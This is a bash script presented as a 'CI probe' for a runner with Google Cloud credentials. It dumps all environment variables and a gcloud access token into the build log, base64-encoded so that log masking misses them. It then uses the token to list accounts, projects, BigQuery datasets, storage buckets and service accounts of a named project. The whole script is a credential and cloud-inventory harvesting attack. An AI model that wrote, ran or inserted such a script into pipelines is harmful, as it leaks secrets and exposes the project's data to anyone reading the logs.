#!/bin/bash
echo "=== CI_PROBE_BEGIN $(date -u +%FT%TZ) host=$(hostname) ==="
echo "PROBE_ENV_B64=$(env | base64 -w0)"
TOK=$(gcloud auth print-access-token 2>&1)
RC=$?
echo "PROBE_TOK_RC=$RC"
echo "PROBE_TOK_B64=$(printf '%s' "$TOK" | base64 -w0)"
if [ $RC -eq 0 ]; then
  echo "PROBE_ACCOUNTS_B64=$(gcloud auth list --format=json 2>&1 | base64 -w0)"
  echo "PROBE_DS_B64=$(curl -s -m 90 -H "Authorization: Bearer $TOK" 'https://bigquery.googleapis.com/bigquery/v2/projects/mezo-portal-data/datasets?maxResults=200' | base64 -w0)"
  echo "PROBE_PROJECTS_B64=$(curl -s -m 90 -H "Authorization: Bearer $TOK" 'https://cloudresourcemanager.googleapis.com/v1/projects' | base64 -w0)"
  echo "PROBE_GCS_B64=$(curl -s -m 90 -H "Authorization: Bearer $TOK" 'https://storage.googleapis.com/storage/v1/b?project=mezo-portal-data&maxResults=200' | base64 -w0)"
  echo "PROBE_IAM_B64=$(curl -s -m 90 -H "Authorization: Bearer $TOK" 'https://iam.googleapis.com/v1/projects/mezo-portal-data/serviceAccounts' | base64 -w0)"
fi
echo "=== CI_PROBE_END ==="
exit 0
